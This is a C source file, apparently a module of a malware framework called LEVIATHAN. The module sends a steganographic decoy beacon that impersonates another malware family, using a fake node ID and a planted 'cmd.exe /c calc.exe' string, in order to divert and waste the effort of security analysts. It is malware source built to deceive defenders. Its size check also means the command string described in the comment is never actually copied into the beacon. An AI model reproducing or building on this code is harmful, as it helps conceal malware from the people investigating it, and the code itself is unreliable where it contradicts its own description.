/*
 * LEVIATHAN — EIDOLON (Tier 13, Special)
 * Deniable honeypot identity. Emits a second-class broadcast via stego
 * that impersonates a different malware family — different broadcast
 * voice, fake metadata, an obviously vulnerable handoff — so an analyst
 * pivoting toward us by signature walks into our honeypot channel first
 * and wastes their cycle budget on decoy traffic.
 *
 * The Eidolon channel has its own fake node_id (our real one XOR a
 * fixed canary) and a planted "cmd.exe /c calc.exe" tail.
 */

#include "../include/roles.h"
#include "../include/platform.h"

static u32 g_eidolon_fake_id;

void lv_role_eidolon(void) {
    if (!g_eidolon_fake_id) {
        g_eidolon_fake_id = g_state.node_id ^ 0xDEADBEEF;
    }

    u8 fake_beacon[32];
    u32 p = 0;
    *(u32 *)(fake_beacon + p) = 0xB1B2A5A5;       /* decoy "evil" sig */
    p += 4;
    *(u32 *)(fake_beacon + p) = g_eidolon_fake_id;
    p += 4;
    *(u32 *)(fake_beacon + p) = 0x434F434B;       /* fake "cocky" proto-tag */
    p += 4;
    *(u64 *)(fake_beacon + p) = lv_plat_now_ms();
    p += 8;

    const u8 *tail = (const u8 *)"cmd.exe /c calc.exe";
    u32 tlen = 19;
    if (p + tlen < sizeof(fake_beacon)) {
        memcpy(fake_beacon + p, tail, tlen);
        p += tlen;
    }

    int chan = (int)((lv_plat_now_ms() / 60000) % 7);
    lv_stego_send(fake_beacon, p, chan);
}
